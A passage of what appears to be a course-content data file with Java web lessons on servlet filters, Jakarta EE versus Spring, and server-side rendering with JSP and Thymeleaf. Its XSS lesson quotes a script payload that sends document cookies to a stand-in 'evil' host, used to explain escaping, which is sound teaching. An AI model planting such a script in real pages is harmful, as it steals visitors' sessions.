  cheat: ['Filter: before → chain.doFilter → after; reject = set status and return.', 'First in, last out; Spring: @Order, small = outside.', 'OncePerRequestFilter against FORWARD/ERROR/ASYNC repeats.', 'getSession(false) asks, getSession() creates.', 'Cookie: HttpOnly, Secure, SameSite=Lax; delete with Max-Age=0 and the same path.', 'Login → changeSessionId(), logout → invalidate().', 'Several instances: Spring Session + Redis; keep sessions small.', 'Exceptions in filters do not reach @ControllerAdvice.'],
}),

'jakarta-ee-map': lesson({
  min: 22,
  learn: ['Say what Jakarta EE is: specifications, not a product', 'Match each specification with its Spring counterpart', 'Read JAX-RS and CDI code as a Spring developer', 'Validate objects with Bean Validation', 'Explain javax → jakarta and plan a migration', 'Place MicroProfile and Quarkus'],
  met: ['Name', 'Is', 'In Spring'],
  boxes: [['spec', 'Specification', 'doc', 'interfaces + rules'], ['impl', 'Implementation', 'gear', 'Hibernate, Tomcat …'], ['server', 'Server', 'server', 'WildFly, Open Liberty'], ['spring', 'Spring', 'sparkle', 'uses some of them']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'MAP', c: ['—'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'Why does my Spring class import jakarta?',
      p: ['Look at the imports of an ordinary Spring Boot project: `jakarta.persistence.Entity`, `jakarta.validation.constraints.NotNull`, `jakarta.servlet.http.HttpServletRequest`, `jakarta.annotation.PostConstruct`. None of this comes from Spring. And in a job advertisement it says “Spring Boot **or** Jakarta EE”, as though these were opposites.',
        'Both are right. Jakarta EE is a collection of **specifications** for server applications in Java. Spring is a framework that uses several of them and has its own answer to others. Whoever knows the map reads foreign projects quickly, and understands why an update from Spring Boot 2 to 3 suddenly changes a thousand import lines.'],
      c: ['key', 'Jakarta EE is a set of interfaces and rules. Spring is a product that uses part of them.'], on: ['spec', 'spring'], f: [['spec', 'spring', 'good', 'JPA, Servlet, Validation']], o: { mem: { c: ['jakarta.persistence', 'jakarta.validation', 'jakarta.servlet', 'jakarta.annotation'], hl: [0, 1, 2, 3] } }, note: 'import jakarta.persistence.Entity;', m: ['import', 'specification', 'used'] },
    { tag: 'THEORY', n: 'Specification and implementation', h: 'A contract and those who fulfil it',
      p: ['A specification consists of three parts: a document, an **API** jar with interfaces and annotations, and a test suite (TCK) that an implementation must pass. The API jar can do nothing by itself. `jakarta.persistence-api` contains `@Entity` and `EntityManager`, but not a line of SQL; Hibernate and EclipseLink do that.',
        'So an application can in theory exchange the implementation. In practice one uses some special feature of Hibernate after a few weeks, and the value lies elsewhere: knowledge, documentation and job descriptions stay valid across vendors. You know the pattern from JDBC. If you have only the API on the class path, you see errors such as “No implementation found”.'],
      c: ['warn', 'An API jar alone does nothing. You always need an implementation at run time.'], on: ['spec', 'impl'], f: [['spec', 'impl', 'good', 'implemented by']], o: { mem: { c: ['JPA → Hibernate', 'Servlet → Tomcat', 'Validation → Hibernate Validator', 'JAX-RS → Jersey'], hl: [0] } }, note: 'jakarta.persistence-api (interfaces)  +  hibernate-core (work)', m: ['JPA', 'contract', 'Hibernate'], hub: [['py', 'composition-solid']] },
    { tag: 'CONCEPT', n: 'The map', h: 'What exists, and what Spring does instead',
      p: ['The table is worth keeping. Four rows are used by Spring itself: Servlet, Persistence, Validation and the annotations `@PostConstruct`/`@PreDestroy`. For dependency injection, REST, transactions, messaging and security Spring has its own programming model, which often existed earlier, as an answer to the heavyweight J2EE of 2003.',
        'You need not learn both worlds. If you know Spring, you recognize the concepts: a CDI bean is a Spring bean, a JAX-RS resource is a `@RestController`, an interceptor is an aspect. The names differ, the ideas hardly do. In interviews at banks and authorities, where much Jakarta EE is running, precisely this translation is asked for.'],
      c: ['tip', 'Translate the concepts; do not learn everything twice.'], on: ['spec', 'spring'], o: { mem: { c: ['CDI ↔ Spring Core', 'JAX-RS ↔ Spring MVC', 'JTA ↔ @Transactional'], hl: [0, 1, 2] } }, note: '@Inject ≈ @Autowired     @Path ≈ @RequestMapping     @ApplicationScoped ≈ singleton', m: ['CDI', 'DI', 'Spring Core'],
      table: [['Specification', 'For', 'Implementation', 'In Spring'], ['Servlet 6.1', 'HTTP', 'Tomcat, Jetty', 'used'], ['Persistence 3.2 (JPA)', 'ORM', 'Hibernate, EclipseLink', 'used (Spring Data)'], ['Validation 3.1', '@NotNull …', 'Hibernate Validator', 'used (@Valid)'], ['CDI 4.1', 'dependency injection', 'Weld', 'Spring Core'], ['REST 4.0 (JAX-RS)', 'REST', 'Jersey, RESTEasy', 'Spring MVC'], ['Transactions 2.0 (JTA)', 'distributed transactions', 'Narayana', '@Transactional'], ['Messaging 3.1 (JMS)', 'queues', 'Artemis', 'JmsTemplate'], ['Faces 4.1', 'server-side UI', 'Mojarra', 'Thymeleaf'], ['Data 1.0', 'repositories', 'Hibernate', 'Spring Data']] },
    { tag: 'CONCEPT', n: 'CDI', h: 'Dependency injection by type',
      p: ['Contexts and Dependency Injection is the core of Jakarta EE. A class with `@ApplicationScoped` is a bean, `@Inject` asks for one, and the container looks for a match **by type**. If there are two, a qualifier decides, an annotation written by yourself. Factory methods carry `@Produces`, events are received with `@Observes`.',
        'The great difference to Spring: scopes. Without an annotation a bean is `@Dependent`, that is, a new object for each injection point, whereas in Spring a singleton is the default. `@RequestScoped` beans are injected as proxies by default. And CDI checks all injection points at **start-up**: a missing or ambiguous bean stops the deployment. Spring understands `@Inject`, `@Named` and `@Qualifier` from `jakarta.inject` too.'],
      c: ['warn', 'Default scope: CDI @Dependent (one per injection point), Spring singleton.'], on: ['spec'], o: { mem: { c: ['@Inject', '@ApplicationScoped', '@Produces', '@Observes'], hl: [0] } }, note: '@ApplicationScoped class Orders { @Inject Payment payment; }', m: ['@Inject', 'by type', '@Autowired'] },
    { tag: 'CONCEPT', n: 'JAX-RS', h: 'REST with @Path',
      p: ['`@Path("/orders")` on the class, `@GET @Path("/{id}")` on the method, `@PathParam("id") long id`, `@Produces(MediaType.APPLICATION_JSON)`, and as return value an object or `Response.status(201).entity(o).build()`. With this you can read every Jakarta REST resource. Errors are turned into responses by an `ExceptionMapper<T>`, corresponding to `@ExceptionHandler`.',
        'One difference that surprises Spring people: a resource class is by default created **anew for each request**, so fields with `@PathParam` are permitted there. In Spring the controller is a singleton and the same field would be a data race. JSON is done by JSON-B or Jackson. Both frameworks run on servlets, so filters and containers from the last lessons apply to both.'],
      c: ['tip', 'JAX-RS resource: one instance per request. Spring controller: one for all.'], on: ['spec', 'impl'], o: { mem: { c: ['@Path', '@GET', '@PathParam', 'Response.status(201)'], hl: [0, 1] } }, note: '@GET @Path("/{id}") public Order get(@PathParam("id") long id) { … }', m: ['@Path', 'REST', '@RequestMapping'], hub: [['rest', 'what-is-rest']] },
    { tag: 'CODE', n: 'Bean Validation', h: 'Rules on the field, errors as objects',
      p: ['The program on the right uses the specification directly, without Spring. `@NotBlank`, `@Min`, `@Email`, `@Pattern` stand on the components of a record; `validator.validate(order)` returns a set of `ConstraintViolation`s. Each of them knows the path (`items[1]`), the message and the wrong value. Nothing is thrown: you decide what to do with it.',
        'Two details that are often asked. Almost all constraints accept **null**: `@Email` on `null` is valid; if the value is mandatory, `@NotNull` or `@NotBlank` must be added. And nested objects are only checked with `@Valid`: without it the wrong postcode in `address` would go unnoticed. Spring calls exactly this validator for `@Valid @RequestBody` and turns the violations into a 400.'],
      c: ['warn', 'null is valid for @Email, @Size, @Min, @Pattern. Nested objects need @Valid.'], on: ['spec', 'impl', 'spring'], o: { mem: { c: ['customer: must not be blank', 'address.zip: must match', 'mail = null ✓'], hl: [2] } }, note: 'Set<ConstraintViolation<Order>> errors = validator.validate(order);', m: ['@Min(1)', 'Hibernate Validator', '@Valid → 400'], hub: [['rest', 'validation']] },
    { tag: 'THEORY', n: 'History', h: 'J2EE, Java EE, Jakarta EE',
      p: ['1999 J2EE: applications in heavy servers, EJB with many interfaces and XML. Rod Johnson’s book of 2002 criticizes this, and out of its code **Spring** arises. 2006 Java EE 5 learns from it: annotations, JPA, plain classes. 2009 comes CDI. In 2017 Oracle gives the project to the Eclipse Foundation; but the rights to the name “Java” and to changing the `javax` packages remain with Oracle.',
        'Hence the new name **Jakarta EE**. Version 8 (2019) was identical to Java EE 8. Version 9 (December 2020) did only one thing: rename all the packages. Version 10 (September 2022) brought new content and the Core Profile for small services, version 11 (June 2025) Jakarta Data and Java 17 as the minimum. Version 12 is in preparation.'],
      c: ['key', 'Jakarta EE 9 was the break: same content, new package names.'], on: ['spec'], o: { mem: { c: ['EE 8: javax', 'EE 9: jakarta', 'EE 10: Core Profile', 'EE 11: Data 1.0'], hl: [1] } }, note: 'javax.servlet.Filter → jakarta.servlet.Filter', m: ['2020', 'EE 9', 'renamed'],
      table: [['Version', 'Package', 'Servlet / JPA', 'Spring Boot'], ['Java EE 8 (2017)', 'javax', '4.0 / 2.2', '2.x'], ['Jakarta EE 9 (2020)', 'jakarta', '5.0 / 3.0', '–'], ['Jakarta EE 10 (2022)', 'jakarta', '6.0 / 3.1', '3.x'], ['Jakarta EE 11 (2025)', 'jakarta', '6.1 / 3.2', '4.x']] },
    { tag: 'PROBLEM', n: 'The renaming', h: 'Why a library breaks without a change of code',
      p: ['For the JVM `javax.servlet.Filter` and `jakarta.servlet.Filter` have nothing to do with one another. A library compiled against the old one calls a class which the new Tomcat does not have: `NoClassDefFoundError: javax/servlet/Filter`. Adding the old API jar only moves the problem: the filter then implements an interface that the container does not know.',
        'So it is **all or nothing**: all libraries of a project that touch Servlet, JPA or Validation must belong to the same generation. An entity with the old `javax.persistence.Entity` is simply overlooked by Hibernate 6 or later: “Not a managed type”. In Maven you find the culprits with `mvn dependency:tree -Dincludes=javax.*`.'],
      c: ['warn', 'Never mix javax and jakarta versions of the same specification.'], bad: ['impl'], on: ['spec'], o: { mem: { c: ['lib: javax.servlet.Filter', 'Tomcat 11: jakarta.servlet.Filter', '≠'], hl: [2] } }, note: 'java.lang.NoClassDefFoundError: javax/servlet/Filter', m: ['old library', 'new server', 'class missing'] },
    { tag: 'SOLUTION', n: 'Migration', h: 'Replace with care: not every javax is meant',
      p: ['A blind replacement of `javax.` by `jakarta.` breaks the code, for part of `javax` belongs to the **JDK** and stays: `javax.sql.DataSource`, `javax.crypto`, `javax.net.ssl`, `javax.naming`, `javax.management`, `javax.swing`. The tab “Migrate.java” shows the distinction. `javax.annotation.PostConstruct` moves, `javax.annotation.processing` stays.',
        'In real projects OpenRewrite does the work: the recipe for Spring Boot 3 or 4 changes imports, dependencies and properties in one go. For libraries without a new version there is the Eclipse Transformer or the migration tool of Tomcat, which rewrite the bytecode. Do not forget strings: `persistence.xml`, `web.xml`, names in configuration files.'],
      c: ['tip', 'JDK packages keep javax. Only the EE packages are called jakarta.'], on: ['spec', 'spring'], o: { mem: { c: ['javax.persistence → jakarta', 'javax.sql stays', 'javax.crypto stays'], hl: [1, 2] } }, note: 'mvn org.openrewrite.maven:rewrite-maven-plugin:run', m: ['1000 imports', 'recipe', 'minutes'] },
    { tag: 'CONCEPT', n: 'Server and profiles', h: 'Who brings everything along',
      p: ['A Jakarta EE server contains implementations of all the specifications; your WAR contains only your own code and is correspondingly small. The **Platform** has everything, the **Web Profile** what web applications usually need, the **Core Profile** only REST, JSON and CDI Lite. Servers: WildFly and JBoss EAP, Open Liberty and WebSphere Liberty, Payara, GlassFish.',
        'Tomcat is **not** one of them: it implements Servlet, JSP (Pages), EL and WebSocket. So `@Inject` in a bare Tomcat does nothing; the field stays `null`. Spring and Tomcat together replace such a server, with the difference that each library comes into your JAR and is updated by you, not by operations.'],
      c: ['warn', 'Tomcat is a servlet container, not a complete Jakarta EE server.'], on: ['server', 'impl'], o: { mem: { c: ['Platform: everything', 'Web Profile', 'Core Profile: REST + CDI Lite', 'Tomcat: Servlet, JSP, EL, WebSocket'], hl: [3] } }, note: '@Inject in plain Tomcat → null', m: ['WAR', 'server', 'brings the libraries'] },
    { tag: 'CONCEPT', n: 'MicroProfile', h: 'The additions for microservices',
      p: ['Jakarta EE says nothing about health checks, configuration from the environment, metrics or retries. **MicroProfile** has filled the gap since 2016: `@ConfigProperty`, `@Retry`, `@Timeout`, `@CircuitBreaker`, `@Liveness`, a typed REST client, JWT, OpenAPI. In Spring the counterparts are `@Value`, Resilience4j or the annotations of Spring Framework 7, Actuator and HTTP interface clients.',
        '**Quarkus** (Red Hat) and **Helidon** (Oracle) implement MicroProfile and parts of Jakarta EE, and do much at build time that others do at start-up. Quarkus uses CDI Lite, JAX-RS and Hibernate; whoever knows these standards is at home there at once. Micronaut uses its own model with `jakarta.inject`.'],
      c: ['tip', 'Jakarta EE + MicroProfile ≈ Spring + Boot Actuator + Resilience4j.'], on: ['spec', 'server'], o: { mem: { c: ['@ConfigProperty ↔ @Value', '@Liveness ↔ Actuator', '@CircuitBreaker ↔ Resilience4j'], hl: [1] } }, note: '@Inject @ConfigProperty(name = "shop.timeout", defaultValue = "2") int timeout;', m: ['health', 'MicroProfile', 'Actuator'] },
    { tag: 'TRADE-OFF', n: 'Spring or Jakarta EE?', h: 'A sober answer',
      p: ['For Jakarta EE: a standard with several vendors, small deployments, long support for application servers. For Spring: a faster pace, far more integrations (cloud, messaging, AI, batch), the larger labour market and community, and uniform documentation from one source. Technically both can do nearly everything that a business application needs.',
        'In interviews avoid the war of faiths. Say: “Spring uses Servlet, JPA and Validation from Jakarta EE and replaces CDI and JAX-RS by its own model. The decision depends on the existing platform and on the team.” That is correct, shows the overview and does not offend anybody in the room.'],
      c: ['key', 'Not opponents: Spring stands on three or four Jakarta specifications.'], on: ['spec', 'spring'], o: { mem: { c: ['standard, several vendors', 'one ecosystem, many integrations'], hl: [0, 1] } }, note: 'Spring Boot 4 → Jakarta EE 11 APIs', m: ['new project', 'team + platform', 'decides'] },
    { tag: 'RECAP', n: 'The rules', h: 'What to remember',
      p: ['Specification, API, implementation, server: if you keep these four words apart, you can place any library. The package name tells you the generation: `javax` up to EE 8 and Boot 2, `jakarta` from EE 9 and Boot 3 on.',
        'Learn the validation well, as you use it every day with Spring. Learn to **read** CDI and JAX-RS. And when an error names a class with `javax.servlet` or `javax.persistence`, look for the outdated library.'],
      c: ['key', 'Four words: specification, API, implementation, server.'], on: ['spec', 'impl', 'server', 'spring'], o: { mem: { c: ['JPA', 'jakarta.persistence-api', 'Hibernate', 'WildFly'], hl: [0, 1, 2, 3] } }, note: 'specification → API jar → implementation → server', m: ['error with javax', 'old library', 'update'],
      table: [['If you see', 'think of'], ['@Inject', '@Autowired'], ['@ApplicationScoped', 'singleton'], ['@Path / @GET', '@RequestMapping / @GetMapping'], ['ExceptionMapper', '@ExceptionHandler'], ['@Observes', '@EventListener'], ['@Produces (CDI)', '@Bean']] },
  ],
  code: { title: 'JAVA', name: 'Main.java', lib: 'Hibernate Validator 9 (hibernate-validator, tomcat-embed-el)', src: `import jakarta.validation.*;
import jakarta.validation.constraints.*;
import java.util.*;

public class Main {
  record Address(@NotBlank String city, @Pattern(regexp = "\\\\d{5,6}") String zip) {}

  record Order(@NotBlank String customer,
               @Min(1) @Max(100) int quantity,
               @Email String mail,
               @Size(min = 1) List<@NotNull String> items,
               @Valid Address address,
               Address unchecked) {}

  public static void main(String[] args) {
    Locale.setDefault(Locale.ENGLISH);
    try (ValidatorFactory factory = Validation.buildDefaultValidatorFactory()) {
      Validator validator = factory.getValidator();
      Address wrong = new Address("Pune", "12");

      System.out.println("Broken order:");
      Order broken = new Order(" ", 0, "nomail", Arrays.asList("tea", null), wrong, wrong);
      validator.validate(broken).stream()
          .map(v -> "  " + v.getPropertyPath() + ": " + v.getMessage() + " (was " + v.getInvalidValue() + ")")
          .sorted().forEach(System.out::println);

      System.out.println("Nulls: " + validator.validate(new Order("ann", 1, null, null, null, null)).size() + " violations");
    }
  }
}`, out: `Broken order:
  address.zip: must match "\\d{5,6}" (was 12)
  customer: must not be blank (was  )
  items[1].<list element>: must not be null (was null)
  mail: must be a well-formed email address (was nomail)
  quantity: must be greater than or equal to 1 (was 0)
Nulls: 0 violations` },
  codes: [
    { title: 'JAVA', name: 'Migrate.java', note: 'Which `javax` imports move to `jakarta`, and which belong to the JDK?', src: `import java.util.*;
import java.util.regex.*;

public class Migrate {
  static final List<String> MOVED = List.of("servlet", "persistence", "validation", "inject", "enterprise", "ws.rs",
      "transaction", "jms", "mail", "faces", "json", "websocket", "ejb", "xml.bind", "annotation");
  static final List<String> JDK = List.of("annotation.processing", "transaction.xa");

  static String migrate(String line) {
    Matcher m = Pattern.compile("\\\\bjavax\\\\.([\\\\w.]+)").matcher(line);
    return m.replaceAll(r -> {
      String rest = r.group(1);
      boolean moved = MOVED.stream().anyMatch(p -> rest.startsWith(p + ".")) && JDK.stream().noneMatch(p -> rest.startsWith(p + "."));
      return (moved ? "jakarta." : "javax.") + rest;
    });
  }

  public static void main(String[] args) {
    for (String line : List.of("import javax.persistence.Entity;", "import javax.sql.DataSource;", "import javax.annotation.PostConstruct;",
        "import javax.annotation.processing.Processor;", "import javax.crypto.Cipher;", "import javax.servlet.http.HttpServletRequest;"))
      System.out.println(migrate(line));
  }
}`, out: `import jakarta.persistence.Entity;
import javax.sql.DataSource;
import jakarta.annotation.PostConstruct;
import javax.annotation.processing.Processor;
import javax.crypto.Cipher;
import jakarta.servlet.http.HttpServletRequest;` },
    { title: 'JAVA', name: 'OrderResource.java', norun: true, note: 'For reading: CDI and JAX-RS, with the Spring equivalent as a comment.', src: `@Path("/orders")                                   // @RestController @RequestMapping("/orders")
@Produces(MediaType.APPLICATION_JSON)
@RequestScoped                                     // a new object per request; Spring: singleton
public class OrderResource {
  @Inject OrderService service;                    // constructor injection / @Autowired

  @GET @Path("/{id}")                              // @GetMapping("/{id}")
  public Order get(@PathParam("id") long id) {     // @PathVariable
    return service.find(id).orElseThrow(NotFoundException::new);
  }

  @POST                                            // @PostMapping
  public Response create(@Valid Order order, @Context UriInfo uri) {    // @Valid @RequestBody
    long id = service.save(order);
    return Response.created(uri.getAbsolutePathBuilder().path("" + id).build()).build();
  }
}

@ApplicationScoped                                 // @Service
class OrderService {
  @Inject Event<OrderPlaced> events;               // ApplicationEventPublisher
  @Transactional                                   // jakarta.transaction, Spring understands it too
  public long save(Order o) { events.fire(new OrderPlaced(o)); return 1; }
  void onPlaced(@Observes OrderPlaced e) { }       // @EventListener
}` },
  ],
  quiz: [
    ['What is Hibernate in the vocabulary of Jakarta EE?', ['A specification', 'An implementation of Persistence', 'An application server', 'A profile'], 1, 'Jakarta Persistence is the specification.'],
    ['What did Jakarta EE 9 change?', ['The package names from javax to jakarta', 'It introduced JPA', 'It removed servlets', 'It requires Java 25'], 0, 'Content stayed the same, names did not.'],
    ['Is `null` valid for a field with only `@Email`?', ['No', 'Only for records', 'Yes', 'It throws an exception'], 2, 'If the value is mandatory, add @NotNull or @NotBlank.'],
  ],
  cheat: ['Specification (document + API + TCK) ≠ implementation ≠ server.', 'Spring uses Servlet, JPA, Validation, @PostConstruct; own model for DI and REST.', '@Inject ≈ @Autowired, @Path ≈ @RequestMapping, @Produces ≈ @Bean, @Observes ≈ @EventListener.', 'CDI default scope: @Dependent; Spring: singleton.', 'javax → jakarta since EE 9; Boot 2 javax, Boot 3/4 jakarta.', 'javax.sql, javax.crypto, javax.net stay: JDK.', 'Constraints accept null; nested objects need @Valid.', 'MicroProfile: config, health, fault tolerance (Quarkus, Open Liberty).'],
}),

'server-side-rendering': lesson({
  min: 23,
  learn: ['Explain how a template becomes HTML', 'Read a JSP and say why it is in decline', 'Write Thymeleaf templates with loops, conditions and links', 'Escape output and recognize XSS', 'Build a form with validation and redirect', 'Decide between server rendering and a single-page application'],
  met: ['Input', 'Step', 'Output'],
  boxes: [['browser', 'Browser', 'globe', 'receives HTML'], ['ctrl', 'Controller', 'code', 'fills the model'], ['model', 'Model', 'db', 'names → objects'], ['view', 'Template engine', 'doc', 'JSP, Thymeleaf']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'RENDERING', c: ['—'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'Who builds the HTML?',
      p: ['There are two answers. Either the server sends finished HTML, and the browser shows it at once. Or it sends an almost empty page plus JavaScript, which fetches JSON and builds the page itself. For internal tools, admin pages, e-mails and many shops the first way is still the simplest: one project, one language, no API between two halves.',
        'You will meet it in any case. Old systems consist of hundreds of JSPs; Spring projects use Thymeleaf; confirmation mails and PDF invoices come from templates as well. In interviews you are asked for the difference between JSP and Thymeleaf, for XSS, and for what happens after a form has been submitted.'],
      c: ['key', 'Server rendering: model + template = HTML, finished on the server.'], on: ['ctrl', 'view'], f: [['ctrl', 'model', 'good', 'fills'], ['model', 'view', 'good', 'reads'], ['view', 'browser', 'good', 'HTML']], o: { mem: { c: ['model: item = Pen', '+ <h1>${item}</h1>', '= <h1>Pen</h1>'], hl: [2] } }, note: 'model.addAttribute("item", item);  return "item";   // templates/item.html', m: ['item', 'render', '<h1>Pen</h1>'] },
    { tag: 'THEORY', n: 'MVC', h: 'Controller decides, view displays',
      p: ['**Model, View, Controller** separates three things. The controller takes the request, calls the service and puts the results under names into the **model**, a map. It returns the **name of a view**, for instance `"item"`. The **view** is a template which only displays: no database access, no calculation of discounts.',
        'In Spring a `ViewResolver` makes a template out of the name: `"item"` → `classpath:/templates/item.html` for Thymeleaf, or `/WEB-INF/jsp/item.jsp`. This works only in a `@Controller`. In a `@RestController` the returned string itself would be the response, and the browser would show the word “item”. This mix-up is one of the most frequent beginner’s mistakes.'],
      c: ['warn', '@Controller + String = name of a view. @RestController + String = the text itself.'], on: ['ctrl', 'model', 'view'], o: { mem: { c: ['return "item"', '→ ViewResolver', '→ templates/item.html'], hl: [1] } }, note: '@Controller class ItemController { @GetMapping("/item/{id}") String show(…, Model model) { … return "item"; } }', m: ['"item"', 'ViewResolver', 'template'] },
    { tag: 'CONCEPT', n: 'JSP', h: 'A page that becomes a servlet',
      p: ['A JSP is HTML with Java in it. At the first request **Jasper** translates it into a servlet, compiles that and runs it: `item.jsp` becomes `item_jsp.java` and then `item_jsp.class`. The fixed text turns into `out.write("<h1>")` statements. So a typing error in a JSP shows only when somebody opens the page, and then as a compile error in a file you have never seen.',
        'The parts: `<%@ page … %>` directive, `<% … %>` Java statements (scriptlet), `<%= … %>` output of an expression, `${item.name}` Expression Language, which calls `getName()`. `request`, `session` and `param` are predefined. JSPs lie under `WEB-INF`, so that nobody can open them directly and bypass the controller.'],
      c: ['key', 'JSP → servlet source → class. After the first request it is ordinary Java.'], on: ['view'], o: { mem: { c: ['item.jsp', 'item_jsp.java', 'item_jsp.class', 'HTML'], hl: [1, 2] } }, note: '<h1>${item.name}</h1>   →   out.write("<h1>"); out.write(…); out.write("</h1>");', m: ['item.jsp', 'Jasper', 'servlet'] },
    { tag: 'PROBLEM', n: 'Scriptlets', h: 'SQL between table rows',
      p: ['Because any Java may stand in a JSP, any Java **does** stand there in old systems: connections, SQL, business rules, three nested loops between `<tr>` tags. This cannot be tested, not reused and hardly read. The way out was the rule “no scriptlets”: only `${…}` and the tag library JSTL with `<c:forEach>`, `<c:if>` and `<c:out>`.',
        'In addition JSP does not fit into modern packaging. It needs a compiler at run time and files in a WAR; in an executable JAR of Spring Boot JSPs are **not supported**. The specification (now Jakarta Pages) still exists, but nobody begins a new project with it. If you inherit one: first pull the logic out of the pages, then replace the pages one by one.'],
      c: ['warn', 'Spring Boot: JSP only in a WAR, not in an executable JAR.'], bad: ['view'], o: { mem: { c: ['<% Connection c = … %>', '<tr> … SQL … </tr>', 'not testable'], hl: [2] } }, note: '<c:forEach items="${items}" var="i"><li><c:out value="${i.name}"/></li></c:forEach>', m: ['JSP', 'Java in HTML', 'unmaintainable'] },
    { tag: 'CONCEPT', n: 'Thymeleaf', h: 'Templates that are valid HTML',
      p: ['Thymeleaf puts its instructions into attributes: `<h1 th:text="${item.name}">Sample</h1>`. A browser opens this file directly and shows “Sample”; on the server the text is replaced. Designers can therefore work on the template without a server. In Spring Boot `spring-boot-starter-thymeleaf` is enough; templates are in `src/main/resources/templates`, with the ending `.html`.',
        'Four kinds of expression do nearly everything. `${…}` reads from the model, with Spring through SpEL. `*{…}` reads from the object chosen with `th:object`. `@{…}` builds links with the context path and encoded parameters. `#{…}` fetches texts from `messages.properties` in the user’s language.'],
      c: ['tip', '${model}  *{selected object}  @{link}  #{translated text}'], on: ['model', 'view'], o: { mem: { c: ['${item.name}', '*{name}', '@{/item/{id}(id=5)}', '#{title}'], hl: [0, 2] } }, note: '<a th:href="@{/item/{id}(id=${i.id})}" th:text="${i.name}">Pen</a>', m: ['template', 'attributes', 'HTML'] },
    { tag: 'CODE', n: 'Loops and conditions', h: 'th:each, th:if, th:classappend',
      p: ['`<li th:each="i, st : ${items}">` repeats the element for each item; `st` is the status with `count` (from 1), `index` (from 0), `even`, `first` and `last`. `th:if="${…}"` removes the whole element if the condition is not fulfilled. `th:classappend` adds a CSS class to those that are there. `|${st.count}. ${i.name}|` joins text and values without plus signs.',
        'The program on the right runs the engine in a `main` method, without a web server. Without Spring Thymeleaf expects the OGNL library for `${…}`; the small class `Spel` uses Spring’s expression language instead, which is exactly what the Spring integration does. Compare the two outputs of the title: `th:text` and `th:utext`.'],
      c: ['key', 'An attribute acts on the element on which it stands, including its tag.'], on: ['view'], f: [['model', 'view', 'good', 'items']], o: { mem: { c: ['Pen → <li>', 'Ink → <li class="big">', 'admin=false → no link'], hl: [1] } }, note: '<li th:each="i, st : ${items}" th:text="|${st.count}. ${i.name}|">x</li>', m: ['2 items', 'th:each', '2 × <li>'] },
    { tag: 'PROBLEM', n: 'XSS', h: 'When the name of a customer is a script',
      p: ['A user calls themselves `<script>fetch("//evil/?c=" + document.cookie)</script>`. If the template writes this name into the page unchanged, the script runs in the browser of **everybody** who opens the page, with their rights. That is stored cross-site scripting. If the text comes straight from the URL, it is called reflected.',
        'The remedy is **escaping** at the output: `<` becomes `&lt;`. Thymeleaf’s `th:text` always does it; only `th:utext` switches it off. JSP’s `${…}` does **not** do it: the second program shows `<script>` arriving unchanged. There you need `<c:out>` or `fn:escapeXml`. Escaping depends on the context: within JavaScript or a URL other rules apply, `th:inline="javascript"` helps.'],
      c: ['warn', 'th:text escapes, th:utext and JSP ${…} do not.'], bad: ['browser'], on: ['view'], f: [['view', 'browser', 'bad', '<script>']], o: { mem: { c: ['th:text → &lt;script&gt;', 'th:utext → <script> ✗', 'JSP ${…} → <script> ✗'], hl: [1, 2] } }, note: '<p th:text="${comment}"></p>   never   <p th:utext="${comment}"></p>', m: ['<script>', 'not escaped', 'runs at the victim’s'], hub: [['rest', 'injection'], ['fast', 'input-security']] },
    { tag: 'CONCEPT', n: 'Forms', h: 'From object to fields and back',
      p: ['`GET /items/new` puts an empty form object into the model. In the template `<form th:object="${form}" th:action="@{/items}" method="post">` and `<input th:field="*{name}">` generate `id`, `name` and `value`. When it is submitted the browser sends `name=Pen&price=3`, and Spring fills a new `ItemForm` with it: **data binding** through constructor or setters.',
        'Use a class of its own for the form and not the entity. Otherwise an attacker adds a field `&admin=true` by hand, and Spring obediently calls `setAdmin(true)`: **mass assignment**. With a record that has only the permitted fields, this cannot happen. If Spring Security is there, `th:action` also inserts the CSRF token as a hidden field.'],
      c: ['warn', 'Never bind a form directly to an entity.'], on: ['browser', 'ctrl'], f: [['browser', 'ctrl', 'good', 'name=Pen&price=3']], o: { mem: { c: ['name=Pen', 'price=3', '→ ItemForm[Pen, 3]'], hl: [2] } }, note: 'record ItemForm(@NotBlank String name, @Min(1) int price) {}', m: ['fields', 'data binding', 'ItemForm'] },
    { tag: 'SOLUTION', n: 'Errors in the form', h: 'BindingResult directly after the object',
      p: ['`String create(@Valid @ModelAttribute("form") ItemForm form, BindingResult errors, …)`. If validation fails, the errors are in `errors`; you return the **same view** again, with status 200 or better 422, and the user sees their entries with messages beside them: `<span th:errors="*{name}">`. No redirect here, otherwise input and errors would be gone.',
        'The position is part of the syntax: `BindingResult` must stand **immediately after** the validated parameter. If anything else is in between, it does not belong to it, and Spring answers with 400 before your method is even called. A value that cannot be converted, such as `abc` for a number, also ends up in the `BindingResult`, with the error code `typeMismatch`.'],
      c: ['key', 'Errors → same view, no redirect. Success → redirect.'], on: ['ctrl', 'view'], bad: ['browser'], o: { mem: { c: ['errors.hasErrors()', '→ "item-form"', 'entries are kept'], hl: [1] } }, note: 'if (errors.hasErrors()) return "item-form";', m: ['price=0', 'BindingResult', 'form again'] },
    { tag: 'SOLUTION', n: 'Success', h: 'Redirect, and a message for one request',
      p: ['After saving: `return "redirect:/items/" + id;`. The browser receives 302 and fetches the new page with GET; F5 repeats only this GET. If you returned the view directly, the address would still be `/items`, and reloading would post the form again: a second order.',
        'But a redirect is a new request, so the model is lost. For the message “Saved” there are **flash attributes**: `redirect.addFlashAttribute("msg", "Saved")`. Spring keeps them in the session until the next request, puts them into its model and deletes them. The third tab shows the complete controller with both ways.'],
      c: ['tip', 'Post → Redirect → Get, message as a flash attribute.'], on: ['browser', 'ctrl'], f: [['browser', 'ctrl', 'good', 'POST'], ['ctrl', 'browser', 'good', '302']], o: { mem: { c: ['POST /items', '302 → /items/7', 'GET /items/7 + msg'], hl: [1] } }, note: 'redirect.addFlashAttribute("msg", "Saved");  return "redirect:/items/" + id;', m: ['POST', 'redirect', 'GET, harmless'] },
    { tag: 'CONCEPT', n: 'Layouts', h: 'One header for all pages',
      p: ['Header, navigation and footer appear on each page. With **fragments** you write them once: `<nav th:fragment="menu(active)">` in `layout.html`, and everywhere `<nav th:replace="~{layout :: menu(\'items\')}"></nav>`. `th:replace` replaces the element, `th:insert` puts the fragment into it. In JSP the counterpart is `<jsp:include>` or a tag file.',
